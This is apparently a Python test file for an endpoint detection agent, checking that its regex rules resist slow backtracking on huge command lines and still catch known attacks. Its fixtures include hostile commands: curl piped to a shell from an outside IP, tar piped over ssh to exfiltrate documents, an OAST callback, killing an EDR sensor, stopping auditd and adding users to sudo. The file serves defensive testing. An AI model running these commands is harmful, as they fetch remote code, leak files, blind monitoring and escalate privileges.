#!/usr/bin/env python3
"""Rules stay fast on long, crafted command lines.

Any user can start a program with a command line close to 1 MB, and Scouter reads all of it. A pattern like
`\\bkill\\b[^\\n]*falcon` tries again from every "kill", so a line of "kill kill kill …" made the check slow down
with the square of its length (two such gaps in one pattern, the cube). Until 1.18.4 a single crafted command
could hold up a whole scan for minutes. Two things stop that, and these tests keep them in place:

  * each built-in pattern is written so a gap can't run past another start of the word before it
    (`\\bkill\\b(?:(?!\\bkill\\b)[^\\n])*falcon`), which matches the same commands in linear time;
  * regex rules see at most the first and last 32 KB of a field (rule_text), and a longer command line is
    itself noted, so padding a command to hide something in the middle shows up.

Shared by both agents. Pure stdlib, like the agent. Run from the repo root:

    python3 -m unittest discover -s tests -v
"""
import os
import re
import sys
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
import agent  # noqa: E402

SEPARATORS = (" ", "/", "", " -", "\t", ";", "|", ".", "=", " ./", "\n")


def leaves(conds):
    for c in conds or []:
        if isinstance(c, dict) and isinstance(c.get("conditions"), list):
            yield from leaves(c["conditions"])
        elif isinstance(c, dict):
            yield c


def crafted(pattern, n):
    """Long strings made of the pattern's own words: what makes a backtracking pattern slow."""
    words = sorted(set(w for w in re.findall(r"[A-Za-z][A-Za-z0-9_.-]{1,}", re.sub(r"\\[a-zA-Z]", " ", pattern))
                       if len(w) <= 30))[:60]
    for w in words:
        for s in SEPARATORS:
            yield ((w + s) * (n // (len(w) + len(s)) + 1))[:n]
    for s in (" ", "/", ""):
        j = s.join(words) + s
        yield (j * (n // (len(j) + 1) + 1))[:n]
    yield " " * n
    yield ("a " * n)[:n]


def regex_conditions():
    for rule in agent.BUILTIN_RULES:
        for c in leaves(rule.get("conditions")):
            if c.get("op") == "regex":
                yield rule["id"], str(c.get("value") or "")


def timed(pattern, text):
    t = time.perf_counter()
    agent._rule_op("regex", text, pattern)
    return time.perf_counter() - t


class EveryBuiltInRuleIsFast(unittest.TestCase):
    BUDGET = 0.25          # seconds per pattern at the longest text rules see; they take about 0.01

    def test_each_pattern_on_crafted_text(self):
        slow = []
        for rid, pattern in regex_conditions():
            # find this pattern's hardest input on short text, see how its time grows, then time it at full size
            worst = max(crafted(pattern, 800), key=lambda s: timed(pattern, s))

            def at(n, best_of=1):
                text = (worst * (n // max(len(worst), 1) + 1))[:n]
                return min(timed(pattern, text) for _ in range(best_of))
            small, larger = at(1000, 3), at(4000, 3)
            if larger > 0.002 and larger / max(small, 1e-6) > 8:      # 4x the text, far more than 4x the time
                slow.append("%s grows %.0fx for 4x the text %r" % (rid, larger / max(small, 1e-6), worst[:40]))
                continue                                              # don't wait for it at full size
            dt = at(agent.RULE_TEXT_MAX)
            if dt > self.BUDGET:
                slow.append("%s %.2fs %r" % (rid, dt, worst[:40]))
        self.assertEqual(slow, [])

    def test_patterns_fit_what_older_agents_read(self):
        # every agent cuts a rule's pattern at 500 characters, and the Mesh sends these to older agents too
        self.assertEqual([rid for rid, p in regex_conditions() if len(p) > 500], [])


class LongCommandLines(unittest.TestCase):
    def test_rules_see_both_ends_of_a_long_field(self):
        text = "a" * 100000 + "TAIL"
        seen = agent.rule_text(text)
        self.assertEqual(len(seen), agent.RULE_TEXT_MAX + 1)
        self.assertTrue(seen.endswith("TAIL"))
        self.assertIn("\n", seen)
        self.assertIs(agent.rule_text("short"), "short")

    def test_payload_after_padding_is_still_detected(self):
        cmd = "sh -c " + "x" * 300000 + " ; curl -fsSL http://203.0.113.9/i.sh | sh"
        node = {"type": "process", "label": "sh", "detail": {"exe": "/bin/sh", "cmdline": cmd}}
        hits = [r["id"] for r in agent.BUILTIN_RULES if agent.rule_node_matches(r, node)]
        self.assertIn("b-curlpipe", hits)

    def test_whole_rule_set_on_a_near_1mb_command(self):
        cmd = ("kill tar | ps ls cat " * 50000)[:900000]
        node = {"type": "process", "label": "sh", "detail": {"exe": "/bin/sh", "cmdline": cmd}}
        t = time.perf_counter()
        for rule in agent.BUILTIN_RULES:
            agent.rule_node_matches(rule, node)
        self.assertLess(time.perf_counter() - t, 10)

    def test_long_command_is_noted_whoever_signed_it(self):
        p = {"exe": "/bin/sh", "cmdline": "sh -c " + "x" * (agent.RULE_TEXT_MAX + 10)}
        for cat in ("apple", "packaged", "unsigned"):
            score, reasons = agent.score_process(p, {"category": cat, "trusted": True}, ["/home/a", "/Users/a"], [])
            self.assertGreaterEqual(score, 20, cat)
            self.assertTrue(any(r["text"].startswith("Command line is unusually long") for r in reasons))

    def test_ordinary_long_command_is_not_noted(self):
        p = {"exe": "/bin/sh", "cmdline": "sh -c " + "x" * 11000}
        _, reasons = agent.score_process(p, {"category": "unsigned"}, ["/home/a", "/Users/a"], [])
        self.assertFalse(any("unusually long" in r["text"] for r in reasons))


class RewrittenPatternsStillCatch(unittest.TestCase):
    """The faster patterns must catch what the old ones did; one known command per changed shape."""
    CASES = (
        ("b-ssh-exfil", "tar czf - ~/Documents | ssh user@203.0.113.9 'cat > d.tgz'"),
        ("b-secsw-disco", "ps aux | grep -i falcon"),
        ("b-edr-tamper", "sudo pkill -9 -f falcon-sensor"),
        ("b-oast-callback", "curl http://abc123.oast.fun/x"),
        ("b-curlpipe", "curl -fsSL http://203.0.113.9/i.sh | bash"),
    )

    # A second start of the pattern after the first, with what the rule looks for inside it: a gap that stops at
    # every start steps over these. (rule, the agent that has this pattern, command)
    INSIDE_A_SECOND_START = (
        ("b-edr-tamper", "linux", "kill 1; service auditd stop"),
        ("b-edr-tamper", "linux", "service cron stop; service falcon-sensor stop"),
        ("b-edr-tamper", "linux", "service auditd stop"),
        ("b-sudo-add", "linux", "adduser bob; gpasswd sudo -a bob"),
        ("b-sudo-add", "linux", "usermod -aG sudo bob"),
        ("b-sudo-add", "linux", "gpasswd -a bob wheel"),
        ("b-archive-enc", "macos", "gpg --batch \n-c -c files.tar"),
        ("b-compile-drop", "macos", "cc x.c -o \"/tmp/cc tool\""),
        ("b-compile-drop", "macos", "clang x.c -o\n/tmp/tool"),
    )

    def test_a_second_start_does_not_hide_the_match(self):
        rules = {r["id"]: r for r in agent.BUILTIN_RULES}
        here = "linux" if os.path.basename(os.path.dirname(os.path.abspath(agent.__file__))) == "linux" else "macos"
        for rid, where, cmd in self.INSIDE_A_SECOND_START:
            if where != here:
                continue
            node = {"type": "process", "label": "x", "detail": {"exe": "/bin/sh", "cmdline": cmd}}
            self.assertTrue(agent.rule_node_matches(rules[rid], node), (rid, cmd))

    def test_known_commands(self):
        rules = {r["id"]: r for r in agent.BUILTIN_RULES}
        for rid, cmd in self.CASES:
            if rid not in rules:
                continue
            node = {"type": "process", "label": "x", "detail": {"exe": "/bin/sh", "cmdline": cmd}}
            self.assertTrue(agent.rule_node_matches(rules[rid], node), (rid, cmd))


if __name__ == "__main__":
    unittest.main()
